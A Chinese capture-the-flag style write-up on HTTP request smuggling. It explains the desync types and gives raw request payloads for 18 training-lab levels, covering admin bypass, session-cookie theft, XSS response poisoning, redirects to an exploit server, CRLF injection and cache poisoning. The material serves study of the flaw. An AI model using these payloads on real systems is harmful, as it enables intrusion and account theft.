---
title: HTTP 请求走私
categories:
  - 2026极客
  - Web
tags:
  - HTTP请求走私
  - 靶场
description: web 靶场
abbrlink: 1a982ffa
date: 2027-01-01 20:40:00
---

<!-- more -->

## 1. 原理与类型

- HTTP 请求一条接一条发送，服务器必须确定请求之间的界限；攻击者构造请求，使前端请求的一部分被后端解释为下一个请求的开头，干扰应用对请求的处理，即请求走私。
- 成因：HTTP/1 规范提供两种指定请求结束位置的方式——`Content-Length` 以字节为单位指定消息体长度，`Transfer-Encoding` 使用分块编码。
- 分块编码把数据切成块（chunk），每块前标明块大小，最后以大小为 0 的块表示结束。

```http
POST /search HTTP/1.1
Host: normal-website.com
Transfer-Encoding: chunked

b
q=smuggling
0
```

- `b` 是第一个数据块大小，十六进制 `b` 即 11；`q=smuggling` 是数据内容；`0` 表示数据块大小为 0 字节，即结束标记。
- 前端与后端对 `Content-Length`、`Transfer-Encoding` 的处理不一致，衍生出三种走私：
  - CL.TE：前端识别 `Content-Length`，后端识别 `Transfer-Encoding`。
  - TE.CL：前端识别 `Transfer-Encoding`，后端识别 `Content-Length`。
  - TE.TE：前后端都支持 `Transfer-Encoding`，通过混淆头部使其中一个服务器不处理它。

### CL.TE

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 13
Transfer-Encoding: chunked

0
SMUGGLED
```

- 前端识别 `Content-Length`，`SMUGGLED` 属于请求体；后端识别 `Transfer-Encoding`，遇到 `0` 认为请求结束。
- 后续字节 `SMUGGLED` 未被处理，被视为下一个请求的开头。

### TE.CL

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0
```

- 末尾 `0` 后需要包含尾随序列 `\r\n\r\n`：第一个换行结束大小为 0 的那一行，第二个换行表示后面没有额外的尾部头，整个分块消息彻底结束。
- 抓包工具会自动更新 `Content-Length`，需要把自动更新关闭。

### TE.TE 混淆方式

- `Transfer-Encoding: xchunked`：一端宽松匹配到 `chunked`，另一端严格匹配失败而忽略该头。
- `Transfer-Encoding : chunked`：冒号前多空格，看前后端是否做去空格处理。
- 两个 `Transfer-Encoding` 头：规范允许一个请求含多个 TE，最后一个必须是 `chunked`；一端发现未知编码直接放弃整段 TE，另一端接受第一行合法的 `chunked` 继续按分块读取。

```http
Transfer-Encoding: chunked
Transfer-Encoding: x
```

- `Transfer-Encoding:[tab]chunked`：制表符在两端解析存在差异。
- `[space]Transfer-Encoding: chunked`：旧规范中行首空格表示上一行的延续，有时会被拼接到上一个头中。
- 换行伪造：

```http
X: X
Transfer-Encoding: chunked
```

- 拆行：

```http
Transfer-Encoding
: chunked
```

## 2. 报文边界与换行

- HTTP 里的换行不只是排版，而是实打实的字节：`\r\n` 占 2 个字节，参与 `Content-Length` 的长度计算。
- HTTP 标准里的换行是 CRLF，写作 `\r\n`：`\r` 是回车（第 1 字节），`\n` 是换行（第 2 字节）。
- 一个空行是连续两个换行，即 `\r\n\r\n`，共 4 个字节；头部与正文之间必须有一个空行隔开。

```http
POST / HTTP/1.1\r\n
Host: xxx\r\n
Content-Length: 3\r\n
\r\n                 <-- 空行，头部结束，正文开始
8\r\n                <-- 正文第 1 行
SMUGGLED\r\n
0\r\n
\r\n
```

### TE.CL 的换行逻辑

- 设定：前端认 TE（分块），后端认 CL。
- 正文按字节排列：

```text
字节序号:  1   2   3   4   5   6   7   8   9   10  11 12 ... 20 21 22
内容:     8   \r  \n  S   M   U   G   G   L   E   D  \r \n 0  \r \n \r \n
          ↑__ 共3字节 _↑  ↑________ 8 字节 _____________↑ ↑_ 0 块结束 _↑
```

- 后端看 `Content-Length: 3`：从正文开头只数 3 个字节——`8`、`\r`、`\n`，认为正文就是 `8\r\n`，在这里直接截断结束。
- 剩下的 `SMUGGLED\r\n0\r\n\r\n` 全部留在缓冲区，成为下一个请求的开头。
- 前端看 `Transfer-Encoding: chunked`，按分块规则读完整段：
  1. `8\r\n`：块大小是十六进制 8，即 8 字节。
  2. `SMUGGLED\r\n`：读 8 字节数据，加上结尾的 `\r\n`。
  3. `0\r\n`：大小为 0 的块，表示结束。
  4. `\r\n`：尾随空行，彻底结束。
- 前端把整段转发给后端。
- 关键点：TE.CL 里 CL 只包住块大小那一行（`8\r\n` = 3 字节），截断点正好在块大小行之后，后面的数据被甩给下一个请求。

### CL.TE 的换行逻辑

- 设定：前端认 CL，后端认 TE。

```text
字节序号: 1   2   3   4   5   6   7   8   9   10  11 12 13
内容:     0   \r  \n  \r  \n  S   M   U   G   G   L   E   D
          ↑_ 块大小 0 _↑ ↑空行↑ ↑_______ SMUGGLED 8 字节 ______↑
```

- 后端看 `Transfer-Encoding: chunked`：
  1. 读 `0\r\n`：大小为 0 的块。
  2. 再读 `\r\n`：分块结束的空行。
- 后端在第 5 个字节处就认为请求彻底结束，剩下的 `SMUGGLED`（第 6~13 字节）留在后端缓冲区，成为下一个请求的开头。
- 前端看 `Content-Length: 13`，从正文开头数 13 个字节：`0`(1) + `\r`(2) + `\n`(3) + `\r`(4) + `\n`(5) + `SMUGGLED`(8~13)，恰好 13 字节。
- 前端认为整段正文包含 `0\r\n\r\nSMUGGLED`，全部转发给后端。
- 关键点：CL.TE 里 CL 包住整段（包括 `0\r\n\r\n` 和后面的走私内容），TE 在 `0\r\n\r\n`（5 字节）处提前结束，把 `SMUGGLED` 甩给下一个请求。

### 对比与记忆

| 对比项 | TE.CL | CL.TE |
| --- | --- | --- |
| 前端认什么 | TE（分块） | CL（长度） |
| 后端认什么 | CL（长度） | TE（分块） |
| 谁提前结束 | 后端，只读 `8\r\n` 3 字节 | 后端，只读 `0\r\n\r\n` 5 字节 |
| 截断点在哪 | 块大小行 `8\r\n` 之后 | 结束块空行 `0\r\n\r\n` 之后 |
| 走私内容 | `SMUGGLED`（跟在块大小后面） | `SMUGGLED`（跟在 `0\r\n\r\n` 后面） |
| CL 长度怎么算 | 只算到截断点：`8\r\n` = 3 字节 | 整段：`0\r\n\r\n`(5) + `SMUGGLED`(8) = 13 字节 |
| 前端为什么放行 | 按 TE 读，读到 `0\r\n\r\n` 才结束 | 按 CL 读，13 字节正好到 `SMUGGLED` 末尾 |

- `\r\n` 算 2 字节，空行 `\r\n\r\n` 算 4 字节。
- TE.CL：CL 很短，砍在块长度行后面（`8\r\n`）。
- CL.TE：CL 很长，包住整个伪造包；TE 砍在 `0\r\n\r\n` 后面。
- TE.CL 要在最后的 `0` 后加 `\r\n\r\n`，是因为分块语法规定结束块必须是 `0\r\n` 再加尾部空行 `\r\n`，少一个前端就认为没发完。

## 3. 协议版本与降级

- 经典走私依赖 HTTP/1.1，HTTP/2 直接发不出去，核心区别在于：HTTP/1.1 用文本行算请求边界，HTTP/2 用二进制帧算边界。

### HTTP/1.1 为什么能走私

- 纯文本协议，判断请求结束只有两种方式：`Content-Length: N` 数 N 个字节结束；`Transfer-Encoding: chunked` 按分块行结束。
- 文本解析器容忍度不同，前后端对 `\r\n`、空格、重复头的理解可能不一致。
- 可以同时塞入 `CL` 和 `TE`，或构造畸形分块，让前端读到的结束点和后端不同。
- 同一条 TCP 连接可以排队发多个请求，边界一旦错位，后面的请求就会粘上前面的残留字节。
- CL.TE、TE.CL、TE.TE 这些经典走私，本质都是文本边界解析分歧。

### HTTP/2 为什么直接发不行

- HTTP/2 是二进制帧：每个请求有明确的 `HEADERS` 帧和 `DATA` 帧。
- 每一帧头部都有 `Length` 字段，精确说明这一帧多少字节。
- `END_STREAM` 标志明确表示请求结束。
- HTTP/2 规范禁止使用 `Transfer-Encoding: chunked`，连接级头部也被严格管理。
- 纯 HTTP/2 端到端里，请求边界由协议帧长度硬性规定，不存在「数文本换行数错」的 CL/TE 错位。

### 降级走私

- 架构为「客户端 HTTP/2 → 前端代理 → 降级成 HTTP/1.1 → 后端」时，前端把二进制帧翻译成文本 HTTP/1.1，处理不严仍会产生 H2.CL / H2.TE 降级走私。
- 基础靶场考的是经典 HTTP/1.1 CL.TE，所以在 Burp Repeater 里必须切到 HTTP/1.1；HTTP/2 降级关则要切回 HTTP/2。

## 4. 前后端解析分歧

- 现实网站很少让业务服务器裸奔，常见架构是 CDN（Cloudflare/Akamai）挡在最前面，或负载均衡（Nginx/ALB）做 HTTPS 终止和转发，或 WAF、API 网关，内网再放真正的业务服务器。
- 同一个 HTTP 请求会被解析两次：前端代理先读一遍，决定转发多少字节；后端业务服务器再读一遍，决定这个请求在哪结束。
- 两者对 `Content-Length` 和 `Transfer-Encoding` 的优先级、格式容错不一样，就会出现前端认为请求结束了而后端还没结束，或后端认为结束了而前端还在转发。
- 多出来的字节留在连接里，被后端当成下一个请求的开头，这就是走私。
- 术语澄清：走私里说的「前端服务器」不是浏览器/网页，而是服务器架构层面的角色。
  - 前端服务器（Front-end server）：反向代理、负载均衡、CDN、网关，如 Nginx、HAProxy、Cloudflare、阿里云 SLB、AWS ALB。
  - 后端服务器（Back-end server）：真正跑业务代码的服务器，如 Tomcat、Node.js、Python/Django、PHP、Java 应用。

## 5. 由浏览器驱动的请求走私

- 普通走私制造的是前端代理与后端服务器之间的失同步；浏览器驱动的请求走私（browser-powered desync）制造的是受害者浏览器与网站服务器之间的失同步，由浏览器发起请求，可借受害者的会话和来源身份完成利用。

### 降级走私

- 前端收 HTTP/2、转发给后端时降级为 HTTP/1.1，请求边界由二进制帧变回文本行，后端按文本规则重新解析。
- 前端按帧长度判断请求结束；降级时会按真实帧长度重写 `Content-Length`，所以用 CL 制造错位往往无效，常改用 `Transfer-Encoding` 或在头名/路径中注入 CRLF 制造分歧。
- H2.CL：前端原样透传 `Content-Length` 且不校验帧长度时，CL 写 0 即可制造错位。
- 降级还会造成单连接上的响应队列错位：前端发出的请求数与后端收到的请求数不一致，多出来的响应被前端缓存，后续正常请求或 bot 请求会取到错位的响应。
- 前端给后端追加的认证头（如 `X-SSL-VERIFIED`、`X-SSL-CLIENT-CN`、`X-FRONTEND-KEY`）可用 CRLF 注入绕过；HTTP/2 里 `\r\n` 能作为普通文本发送，降级后变成真正的换行。
- 靶场对应：H2.TE 降级窃取 cookie、H2.CL 降级重定向 XSS、H2 CRLF 注入回显请求头、H2 CRLF 注入无 body 错位、H2 隧道与认证头伪造、H2 路径 CRLF 隧道 XSS。

### CL.0

- 前端按 `Content-Length` 判断请求边界；后端对某些端点（静态文件、服务器级重定向）忽略 `Content-Length`，默认请求体长度为 0，读完头部就响应。
- 前端照常把 body 转发过去，后端提前结束该请求，body 字节留在后端连接里，被当作下一个请求的开头。
- 需要 `Connection: keep-alive` 让连接保持复用，否则残留字节随连接关闭一起消失。
- 漏洞点集中在静态资源或重定向端点，例如 `/resources` 下的静态文件、返回 302 的目录路径。
- 靶场对应：CL.0 静态资源越权访问。

### 客户端侧去同步（client-side desync, CSD）

- 利用的是 CL.0 端点加浏览器连接复用，不依赖畸形头，也不依赖前后端解析差异。
- 前提：HTTP/1.1 且 Connection 为 keep-alive（HTTP/2 不复用连接）；存在 CL.0 端点，例如服务器级重定向端点，收到请求头就回应、不读 body。
- 由受害者浏览器用 `fetch` 发出带 body 的请求到 CL.0 端点；服务器只读头部就回应，body 字节留存在连接里，等待下一段填充。
- 浏览器紧接着在同一连接上发出的下一条请求，会被残留 body 吞掉请求行或请求头的一部分，拼成一条新的请求。
- 第一条请求写成跨域，浏览器会拒绝交付响应并抛错，在 `catch` 中立即补发第二条请求，避免两条请求之间插入其它请求。
- `credentials: 'include'` 让浏览器带上 bot 的 cookie，并从带 cookie 的连接池中取连接。
- 第二条请求用 `no-cors` 方式发送，不带跨域限制。
- 尽管不涉及协议降级，JS 字符串中的换行仍要写成 `\r\n`：单引号字符串里直接写真换行是语法错误，`\n`（LF）也不是标准的 HTTP 换行。
- 靶场对应：客户端侧去同步 CL.0。

### 暂停型 CL.0（pause-based CL.0）

- 普通 CL.0 靠端点不读 body；暂停型 CL.0 靠后端等待 body 超时——后端已经回复响应，但连接不关闭。
- 前提：前端流式转发，收到多少字节就转发多少，而不是等整个 body 收完。
- 后端（Apache）默认读取超时为 60 秒；发送请求后等 60 秒，后端直接回复响应但不关闭连接，此时补发 body，后端认为该请求已处理完，把 body 当作新请求的开始。
- 一次请求要拆成两段发送：用 Turbo Intruder 设定延时，在请求中间暂停超过 60 秒，无论是否收到响应都继续发送后半段。
- 靶场对应：暂停型 CL.0。

## 6. 靶场

### 1. CL.TE 基础探测

- 题干说明前端服务器不支持分块编码，即 CL.TE。
- BP 抓正常请求，发送到 Repeater，在 Inspector 请求属性中把 HTTP/2 改为 HTTP/1.1，关闭 `Content-Length` 自动更新。

```http
POST / HTTP/1.1
Host: 0a0e00ea04a63c86836b410700bb0021.web-security-academy.net
Content-Length: 22
Transfer-Encoding: chunked

0

GET /404 HTTP/1.1
键: 值
```

- 前端完整读取所有内容发往后端；后端按分块编码读取，遇到 `0` 认为请求结束，`GET /404 HTTP/1.1` 等后续内容留在缓冲区。
- 再发正常请求，留存内容被拼接在正常请求前：

```http
GET /404 HTTP/1.1
键: 值GET / HTTP/1.1
Host: target.com
...
```

- 按解析规则，原请求体的第一行被吸收为请求头的 `键: 值` 格式并被忽略，后端实际请求路径变成 `/404`（不存在的路径），返回 404。

### 2. TE.CL 基础走私

- 前后端处理逻辑与上一关对调（前端 TE，后端 CL）。

```http
POST / HTTP/1.1
Host: 0ac40013036b55df80f2bc380021003a.web-security-academy.net
Content-Length: 4
Transfer-Encoding: chunked

2c
GET /404 HTTP/1.1
Content-Length: 15

x=1
0


```

- `0` 后的两个换行是分块编码结束的信号。
- 与 CL.TE 不同，通过走私段自带 body 来消化 chunk 尾巴：若照搬上一关的做法，请求会被拼接在 `0` 后面，被解析器当作非法头读取，导致 400。
- 因此构造一个自带请求体的请求，把 `0` 以及拼接进来的内容当作请求体吃进去，绕过报错。

### 3. CL.TE 越权访问 admin

- 利用 CL.TE 走私越权访问；不知道账号密码，直接访问 admin 路由被锁。

```http
POST / HTTP/1.1
Host: 0a27001804db956c80cbad3e002100cf.web-security-academy.net
Content-Length: 30
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Q: J
```

- 发送两遍后回显 `Admin interface only available to local users`，即后端检查请求头，只放行回环地址，因此需要在请求头中加入 `Host: 127.0.0.1`。
- 只做这一处理，请求头会与第二次新发送的报文冲突导致错误，因此需要构造 CL，把第二次发送的报文完全吞入请求体中。

```http
POST / HTTP/1.1
Host: 0a27001804db956c80cbad3e002100cf.web-security-academy.net
Content-Length: 68
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: localhost
Content-Length: 20

Q=J
```

- 尝试 `Host` 写 `127.0.0.1` 无法通过，推测后端严格匹配 `localhost` 字面量；实战中 `127.0.0.1` 更常见。

### 4. TE.CL 越权删除用户

- TE.CL 走私越权访问。

```http
POST / HTTP/1.1
Host: 0a05007104d679e081e857af00b60039.web-security-academy.net
Content-Length: 4
Transfer-Encoding: chunked

3f
GET /admin HTTP/1.1
Content-Length: 20
Host: localhost

Q=J
0


```

- 删除用户，加上 delete 参数：

```http
POST / HTTP/1.1
Host: 0a05007104d679e081e857af00b60039.web-security-academy.net
Content-Length: 4
Transfer-Encoding: chunked

56
GET /admin/delete?username=carlos HTTP/1.1
Content-Length: 20
Host: localhost

Q=J
0


```

### 5. CL.TE 泄露前端追加头

- 前端转发请求时会添加一个请求头，值为真实 IP，头名未知。
- 先走私一个请求，让后端把前端加了头的请求作为数据回显，从响应中读出头名，再进行走私。
- 获取请求头时最好加上 `Connection: close`，让这条请求发出后不再处理后续请求，防止残片影响。
- 需要有回显位：抓包可知只有根目录下 `search` 参数的值会被打印出来，且 `search` 以 POST 形式传递，所以方法用 POST。

```http
POST / HTTP/1.1
Host: 0a6000f004d74ba580bca3d500150092.web-security-academy.net
Content-Length: 56
Transfer-Encoding: chunked

0

POST / HTTP/1.1
Content-Length: 200

search=test
```

- 响应体中搜索 `test`，可在下文发现前端添加的请求头名为 `X-ltcDWq-Ip`。
- 接下来进行走私，此关检测的 host 为 `127.0.0.1`。

```http
POST / HTTP/1.1
Host: 0a6000f004d74ba580bca3d500150092.web-security-academy.net
Content-Length: 107
Transfer-Encoding: chunked

0

GET /admin/delete?username=carlos HTTP/1.1
X-ltcDWq-Ip: 127.0.0.1
Content-Length: 200

search=test
```

### 6. CL.TE 窃取 bot 请求

- CL.TE 走私窃取 bot 请求：通过自己发送的评论请求，把 bot 的请求吞进评论内容，从而读取其 cookie。
- 抓正常评论的包，body 中参数为 `csrftoken`、`postId`、`comment`、`website`。
- 把 body 中的参数调整到最后：走私的请求会把 bot 的请求拼接在最后，所以尾项需要是 `comment` 才能回显在评论里。
- 删掉不必要的信息（保留 cookie），改造成走私请求。

```http
POST / HTTP/1.1
Host: 0afb00d104584add807d0d9f00940008.web-security-academy.net
Content-Length: 219
Transfer-Encoding: chunked

0

POST /post/comment HTTP/1.1
Cookie: session=sazX3T0vbZwW7R6h566nS6SAsxRuih2W
Content-Length: 650

csrf=3eRqSv1YVuw5x5LaZD9zDYacwVyoZoZr&postId=7&name=1&email=qxz5122@qq.com&website=http://www.q.com&comment=qqqQ
```

- BP 抓包时会把信息二次编码，导致 `@`、`://` 这类特殊符号无法被解码出来，报非法邮箱、非法网址，需要手动把两次编码后的数据还原。
- 发送请求后等待一会，捕获到 bot 定时发送的请求，刷新网页，评论区中我们发送的评论里带上了 bot 的信息（连续发送间隔太短会劫持到自己的请求）。

![bot 请求头被吞入评论](01-bot-comment-header.png)

- 读取到 session 值为 `rFoh1AcFQ7nKLStL5Ej39qkwh4peBGXv`。
- 在 my account 页面把 cookie 改为该值登录。

### 7. CL.TE 响应投毒 XSS

- CL.TE 走私投毒响应：把带 XSS 的 `User-Agent` 走私给后端，让 bot 收到的响应为走私响应而非它请求的响应，从而执行 XSS。
- 前端源码中有 input 接收 `User-Agent` 信息并直接拼接进 `value`，可闭合逃逸。
- 尝试输入 `"><script>alert(1)</script>`，页面弹窗，存在 XSS；目标变为让 bot 浏览器执行 XSS，bot 会定时对页面发起请求。
- 构造走私请求：

```http
POST / HTTP/1.1
Host: 0a3400da0471928a806fbc2400e90007.web-security-academy.net
Content-Length: 102
Transfer-Encoding: chunked

0

POST /post?postId=5 HTTP/1.1
Content-Length: 20
User-Agent: x"><script>alert(1)</script>

x=1
```

- 发送后等待几秒，bot 发送请求，刷新界面即可。

### 8. H2.TE 降级窃取 cookie

- 基于 HTTP/2 协议降级（前端用 HTTP/2，转发至后端降级为 HTTP/1.1）。
- 前端依靠帧长度，分块编码与内容长度声明均失效；后端收到降级后的 HTTP/1.1，分块编码生效。
- 不能用 CL 置 0 走私：前端降级 HTTP/2 时会按帧的真实长度重新生成 `Content-Length`，内容长度被覆盖修改。
- 放入 `Transfer-Encoding`：后端见到 TE 优先于 CL，成功走私。
- 走私请求中夹带一个完整请求，前端发送的请求数是 1，后端经降级收到的请求数是 2，数量上形成错位。
- 后端返回两条 404 响应，前端只输出一条，另一条 404 被缓存，两者形成步长为 1 的差距。
- 此时发送正常请求，回显为缓存的 404；而后端的处理结果又被前端缓存。
- 此时 bot 发送请求，回显为我们前面发送请求的处理结果，bot 的响应被缓存。
- 最后再发送正常请求，回显为 bot 请求的响应体，由此窃取 bot cookie。
- 构造错位走私体，HTTP 协议设为 2：

```http
POST /404 HTTP/2
Host: 0a02000603c963e580af3fe900e900f3.web-security-academy.net
Transfer-Encoding: chunked

0

GET /404 HTTP/1.1
Host: 0a02000603c963e580af3fe900e900f3.web-security-academy.net


```

- 第一次发送返回 404，错位产生；等待 bot 发送请求。
- 另外发送一个普通请求（不能发送走私包，否则滞后更严重），在响应中看到 302 重定向，即 bot 登录成功的跳转响应。

![bot 登录成功后的 302 与 Set-Cookie](02-bot-session-302.png)

- 读取到 cookie 为 `session=KG5CNLABIN432Js2kPLIRFd5Bxup9CS9`，用该 cookie 登录后删除账户。

### 9. H2.CL 降级重定向 XSS

- H2.CL 走私，同样是协议降级；目标是让 bot 访问主页时加载并执行托管在攻击者服务器上的 XSS。
- HTTP/2 降级中，前端对内容原样传输 `Content-Length`，不做帧校验，因此 `Content-Length` 为 0 即可实现走私。
- `/resources` 是存放静态资源的目录，资源从 `/resources/` 加载；缺少尾随 `/` 的目录路径请求会自动返回 302 补齐 `/`。
- 时机问题：bot 先请求首页 HTML 再解析，遇到标签才加载脚本。
- 若 302 重定向被交给首页导航请求（HTML 请求），会以 HTML 方式打开攻击者服务器上的内容，`alert(document.cookie)` 被当作文本而不触发。
- 只有加载文件（落在 script 标签中）被重定向时，攻击者服务器上的文本才会执行。
- 为避免卡时机，尝试在服务器上把两种内容都写入，结果失败：JS 先将整个文件解析再执行，原始文本中的 script 标签会让 JS 出现语法错误（提前闭合），语句无法执行。
- 访问目录 `/resources` 时服务器返回 302 重定向到 `/resources/`，构造跳转时从请求头 `Host` 获取地址拼接完整 URL。
- 因此构造请求走私，把 `Host` 改为攻击者服务器，后端返回重定向到攻击者服务器的响应，用户被跳转后执行 XSS 弹窗。
- 构造走私：

```http
POST / HTTP/2
Host: 0a7e0042042ef844819b487900b40077.web-security-academy.net
Content-Length: 0

GET /resources HTTP/1.1
Host: exploit-0a6700d904b4f85f817d4747010c00c7.exploit-server.net
Content-Length: 20

Q=J
```

- 多次点击发送：与上一关不同，此关走私请求的响应是 302 重定向，意图捕获 bot 请求，每发送一次堆在前端的 302 就多一份，捕获 bot 的概率更大。
- 观察到返回的响应为 302 即说明走私成功，等待 bot 定时任务触发即可。
- 这里的走私请求需要写 `Host` 并改为攻击者服务器地址：前面关卡的走私请求搭载外部请求进行寻址、直接送入后端，不需要二次寻址；这次需要提取 `Host` 中的 URL 拼接重定向目标，所以必须设置。

### 10. H2 CRLF 注入回显请求头

- CRLF 注入：HTTP/2 与 HTTP/1.1 对头的定义不同。
- HTTP/1.1 的纯文本定义中 `\r\n` 无法作为文本字符发送，一发包就会被解析为换行；HTTP/2 中 `\r\n` 可以作为文本发送，存在降级就能人为构造换行。
- HTTP/2 一般不接收分块编码的请求头（删除、拒绝等）；第 8 关夹带分块编码的包能成功发到后端是靶场的特殊设置。
- HTTP/2 理论上只接收 `Content-Length` 声明并校验，确保声明值与实际二进制帧长度相同。
- 插入真正的换行符：在侧栏 Inspector 中找到请求头，修改时按 Shift+Enter 输入两个字节的换行。
- 回显点位选 `search` 参数，参数值会完整回显在页面。

```http
POST / HTTP/2
Host: 0a610008036bd8ee9a923a190017004c.web-security-academy.net
X: x\r\nTransfer-Encoding: chunked

0

POST / HTTP/1.1
Content-Length: 1200
Cookie: session=PfEdBzM3UozR8Q1SnLuFFXwiOM8knnUH; _lab_analytics=rukqyd4iuyUmkn1rkD19qu7Ejh0F0dQS4ABM2lUqWC9T5s6nxFOwnTeepMbWnl2XIm1XTfxwxKv0pkeqNtFvaaX36eXmiyY1no851AnsfYUNiLbTqM9aSr9phQXE3qjMQjDFqRPhXUdD7Aj5mPH0TSMfvLdsP0P1nzfcttUL1lBURp5CCLQ0prRjqha7KZhrdHBpnWfqvdJ96jIlLqfeoSauyHZk4B9ymkChrZEFlHHD0s5cMgRxKBIWCr53LaxN

search=test
```

- 发包时携带自己登录时的 cookie，使查询参数回显在自己浏览器上。

![search 回显 bot 请求头与 cookie](03-search-reflect-bot-cookie.png)

### 11. H2 CRLF 注入无 body 错位

- CRLF 注入：上一关走私 bot 的 cookie 到 search 回显，这关走私 bot 登录的 302 到页面。
- 按上一关格式构造走私请求制造错位，失败。
- 实测要这种方法成功，至少需满足两点：
  - 降级时前端根据帧长度补充 `Content-Length`，需要后端接收 CL.TE 并存请求。
  - 后端忽略前端补充的 `Content-Length`，选择分块编码读取请求体。
- 上一关能成功，是因为靶场环境特意把这两点都设为可用；这关环境差异导致无法通过。
- 正确解法：外层请求不带请求体，直接把整条请求拼接进请求头中制造错位，切点位于头部，不依赖后端分块能力，也不撞 `Content-Length` 声明。
- 构造走私请求：

```http
GET /x HTTP/2
Host: 0a3a000303c1d52180f294ce00d2003d.web-security-academy.net
x: y\r\n\r\nGET /x HTTP/1.1\r\nHost: 0a3a000303c1d52180f294ce00d2003d.web-security-academy.net
```

- 后端解析头部时，两个换行一个用于结束 `x` 键，一个用于结束头部；头部后紧跟的完整 404 请求被成功走私。

### 12. 0.CL 早响应端点 XSS

- 0.CL：前端认为请求没有 body（0 字节），后端却认为还要读取 N 字节，导致下一条请求开头的 N 个字节被当作 body 吞掉；字节边界错位使剩下的片段被解析为一个新请求。
- 前提：前后端解析严格与宽松不一致。`Content-Length : N`（冒号前有空格）：HTTP/2 只识别精确的头部名，前端判定为非法并按 0 处理 body；后端有 trim 函数去首尾空格，识别成功并等待 N 字节。
- 需要早响应端点：若后端一直等待 body 才响应，前端等后端响应、后端等前端字节，进程占用导致死锁；需要不等 body 就回应且不断开连接的端点。
- 探测结果：`GET /resources/css/anything` 返回 302，`GET /resources/images/blog.svg` 返回 200。
- XSS 反射点：`User-Agent` 存在闭合逃逸。
- 流程第一段：

```http
POST /resources/css/anything HTTP/1.1
Host: <lab>
Connection: keep-alive
Content-Length : {第二段请求的请求头长度(到Y为止)}
```

- 此请求到后端，后端读完请求头判定为重定向后立刻返回 302；前端认为请求已处理完成，后端在等待 N 字节。
- 流程第二段：

```http
POST / HTTP/1.1
Host: <lab>
Content-Length: {任意匹配数字 避免报文被当作新请求即可}
X: YGET /404 HTTP/1.1
Host: <lab>
Connection: keep-alive

GET /post?postId=1 HTTP/1.1
Host: <lab>
User-Agent: a"/><script>alert(1)</script>
Content-Length: 5

x=1
```

- 请求头（到 Y 为止）作为填充块，发往后端会被填充为 body；后端处理完 body 后不会返回响应给前端（后端返回的响应即开始的 302，此处仅做补齐）。
- 前端认为这是第二条请求，等待响应。
- 后端继续往下处理，后面的 `GET /404` 被分割出来，后端把 GET 404 当作正常请求，返回 404 给前端，补齐响应数，同步前后端。
- 后端继续处理，实施走私：`Content-Length` 声明大于实际请求体，bot 发送请求时前端在等待响应，前面残留的走私请求体被补齐两个字节，作为 bot 请求的响应发往前端，回带逃逸字符串实现 XSS。
- 本质是制造异步请求，捕获 bot。

### 13. CL.0 静态资源越权

- 从网页走 admin 会被前端拦截，需要把请求走私到后端释放。
- CL.0：后端在特定情况下（如请求静态文件、服务器级跳转）会忽略 `Content-Length`，默认请求体长度为 0；前端代理依据内容长度声明判断请求边界。
- 探测脆弱端点：`/resources` 下的静态文件存在 CL.0。
- 构造走私请求：

```http
POST /resources/images/blog.svg HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Cookie: session=YOUR-SESSION-COOKIE
Connection: keep-alive
Content-Length: 48

GET /admin/delete?username=carlos HTTP/1.1
Q: J
```

- 原理比 0.CL 简单：前端认为这是一条请求，按内容长度声明读取；后端忽略 `Content-Length`，把 `GET` 当作第二条请求执行。
- 记得 `Connection` 设为 keep-alive，让 TCP 保持流处理。

### 14. CL.TE 走私非法方法 GPOST

- 利用 CL.TE 走私非法请求 `GPOST`。

```http
POST / HTTP/1.1
Host: <lab>
Connection: keep-alive
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

### 15. TE.CL 走私非法方法 GPOST

- 利用 TE.CL 走私非法请求 `GPOST`。

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-length: 4
Transfer-Encoding: chunked

2b
GPOST / HTTP/1.1
Content-Length: 15

x=1
0


```

### 16. TE.TE 混淆走私

- TE.TE 混淆走私：同一请求中两个互相冲突的 `Transfer-Encoding`，前端解析前一个，后端解析后一个。
- 把后一个改为非法值，后端便认为此请求不存在有效的 `chunked`，改用 CL 解析，实际攻击形态为 TE.CL。
- 构造请求走私：

```http
POST / HTTP/1.1
Host: <lab>
Content-length: 4
Transfer-Encoding: chunked
Transfer-encoding: Q

2b
GPOST / HTTP/1.1
Content-Length: 15

x=1
0


```

- `Content-length` 为 4，后端实际读取的是 `2b\r\n`。

### 17. CL.TE 缓存投毒劫持静态 JS

- CL.TE 请求走私，将 `GPOST` 改为让前端缓存中的 JS 文件响应变为指向攻击者服务器的 302。
- 前端会缓存某些响应，按请求的 URL 记录对应响应，下次遇到相同 URL 直接返回缓存响应，不再转发给后端。
- 缓存键一般为 URL 路径，缓存值即完整响应。
- 构造走私 302：

```http
POST / HTTP/1.1
Host: <lab>
Content-Length: 88
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Host: <exploit-server>
Content-Length: 10

x=1
```

- 后端返回两个请求的响应：一个给前端，一个是到攻击者服务器的 302。
- 发出对静态资源 JS 文件的请求，让前端接收 302 并缓存：

```http
GET /resources/js/tracking.js HTTP/1.1
Host: <lab>
Connection: close
```

- 此后所有访问该静态资源的请求均被重定向到攻击者服务器，执行其中的脚本。
- 攻击者服务器的路径设置为 `post`，`Content-Type` 设置为 `text/javascript; charset=utf-8`，使浏览器将内容作为脚本加载，body 输入 `alert(document.cookie)`。

### 18. CL.TE 缓存欺骗窃取 API key

- CL.TE 走私进行缓存欺骗：通过走私 bot 的信息让缓存误存，从而把 bot 的信息写入缓存并窃取。
- 前提：`/my-account` 的响应中不含抗缓存头（如 `Cache-Control: no-store`），允许缓存层抓取；bot 向前端发起的请求需要是静态资源请求，以此触发缓存。
- 构造请求走私：

```http
POST / HTTP/1.1
Host: <lab>
Content-Type: application/x-www-form-urlencoded
Content-Length: 42
Transfer-Encoding: chunked

0

GET /my-account HTTP/1.1
X-Ignore: X
```

- 走私请求中不能含 `Host`、`Cookie` 等，防止请求头冲突导致报错。
- 等待 bot 发送请求，信息被拼接进走私请求中；前端转发 bot 的静态请求后，接收到后端返回的走私请求响应，按静态资源请求处理，把信息全部写入缓存，相当于 bot 访问了 account 页面。
- 随后用无痕模式打开首页，触发静态资源请求并命中被投毒的缓存，在 BP 响应体中直接搜索 API key 即可找到。

